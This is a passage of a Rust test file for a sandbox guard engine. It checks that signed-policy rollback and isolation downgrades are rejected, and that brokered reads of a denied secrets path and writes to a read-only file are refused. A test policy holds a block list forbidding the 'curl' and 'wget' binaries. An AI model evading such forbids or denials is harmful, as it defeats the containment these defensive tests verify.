                preloaded_policy_bytes: None,
                preloaded_cedar_bytes: None,
            },
        )
        .is_err());
    }

    // Valid init succeeds, creates owner-only state_dir, and seeds anti-rollback timestamp.
    let mut engine = init_guard_engine_with_policy_options(
        GuardInitOptions {
            policy_path: &policy_path,
            base_dir: Some(&ws),
            state_dir: Some(&state),
            root_pubkey_hex: None,
            require_cert: false,
            require_holder_pop: false,
            seal_key_hex: None,
            revocation_file: None,
        },
        PolicySignatureOptions {
            policy_pubkey: Some(signer_pk),
            policy_sig_path: Some(&sig_path),
            cedar_path: None,
            preloaded_policy_bytes: None,
            preloaded_cedar_bytes: None,
        },
    )
    .unwrap();
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let mode = std::fs::symlink_metadata(&state)
            .unwrap()
            .permissions()
            .mode()
            & 0o777;
        assert_eq!(mode, 0o700);
    }

    // Strengthen to v2 (L1, degraded_l1=false, add wget, newer timestamp).
    let v2_toml = r#"
version = 1
name = "s4c-v2"
[execution]
isolation = "L1"
allow_degraded_linux_l1_without_userns = false
[operator_forbid]
binaries = ["curl", "wget"]
[filesystem]
workspace_read = ["."]
workspace_write = ["."]
"#;
    let env_v2 = sign_policy_bytes(
        v2_toml.as_bytes(),
        None,
        signer_seed,
        "org/sec",
        now.saturating_sub(10),
        Some(now + 3600),
    )
    .unwrap();
    std::fs::write(&policy_path, v2_toml).unwrap();
    write_policy_envelope(&sig_path, &env_v2).unwrap();
    assert!(matches!(
        engine.handle_request(GuardRequest::PolicyReload { cert_chain: None }),
        GuardResponse::Ok { .. }
    ));
    assert_eq!(engine.policy().manifest.name, "s4c-v2");

    // Attempt rollback to v1 (validly signed with older issued_unix_s) -> MUST reject!
    std::fs::write(&policy_path, v1_toml).unwrap();
    write_policy_envelope(&sig_path, &env_v1).unwrap();
    assert!(matches!(
        engine.handle_request(GuardRequest::PolicyReload { cert_chain: None }),
        GuardResponse::Denied { ref reason, .. } if reason.contains("rollback")
    ));
    assert_eq!(engine.policy().manifest.name, "s4c-v2");

    // Attempt newer-signed downgrade of isolation / operator_forbid -> MUST reject!
    let v3_downgrade = v2_toml
        .replace("s4c-v2", "s4c-v3-bad")
        .replace(r#"isolation = "L1""#, r#"isolation = "L0""#);
    let env_v3 = sign_policy_bytes(
        v3_downgrade.as_bytes(),
        None,
        signer_seed,
        "org/sec",
        now.saturating_sub(5),
        Some(now + 3600),
    )
    .unwrap();
    std::fs::write(&policy_path, &v3_downgrade).unwrap();
    write_policy_envelope(&sig_path, &env_v3).unwrap();
    assert!(matches!(
        engine.handle_request(GuardRequest::PolicyReload { cert_chain: None }),
        GuardResponse::Denied { ref reason, .. } if reason.contains("isolation downgraded")
    ));
    assert_eq!(engine.policy().manifest.name, "s4c-v2");

    drop(engine);
    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn s4c_broker_case_preserved_denied_prefix_and_ro_over_rw_via_engine() {
    let dir = fresh_temp_dir("s4c_broker_ro");
    let ro_dir = dir.join("ro");
    let secret_dir = dir.join("MixedCaseSecret");
    std::fs::create_dir_all(&ro_dir).unwrap();
    std::fs::create_dir_all(&secret_dir).unwrap();
    std::fs::write(ro_dir.join("locked.txt"), b"immutable").unwrap();
    std::fs::write(secret_dir.join("cred.txt"), b"secret").unwrap();

    let policy = CompiledPolicy::from_toml_str(
        r#"
version = 1
name = "s4c-broker"
[execution]
isolation = "L1"
[filesystem]
workspace_read = ["./ro"]
workspace_write = ["."]
denied_prefixes = ["MixedCaseSecret"]
[approvals]
require_on_write = false
"#,
    )
    .unwrap();
    let mut engine = GuardEngine::new(GuardRuntimeConfig {
        policy,
        base_dir: dir.clone(),
        vault: None,
        approvals: None,
        crl: None,
        revocation_list: None,
        budgets: None,
        session_state: None,
        wal: None,
        cert_root_pubkey: None,
        require_cert: false,
    });

    assert!(matches!(
        engine.handle_request(GuardRequest::BrokerFileRead {
            path: "MixedCaseSecret/cred.txt".into(),
            max_bytes: None,
            as_opaque_handle: false,
            allowed_hosts: vec![],
            allow_fs_write: None,
            cert_chain: None,
        }),
        GuardResponse::Denied { .. }
    ));
    assert!(matches!(
        engine.handle_request(GuardRequest::BrokerFileWrite {
            path: "ro/locked.txt".into(),
            content_b64: B64.encode(b"overwrite"),
            append: false,
            cert_chain: None,
            approval_ticket_id: None,
        }),
        GuardResponse::Denied { .. }
    ));
    assert_eq!(
        std::fs::read(ro_dir.join("locked.txt")).unwrap(),
        b"immutable"
    );

    let _ = std::fs::remove_dir_all(&dir);
}
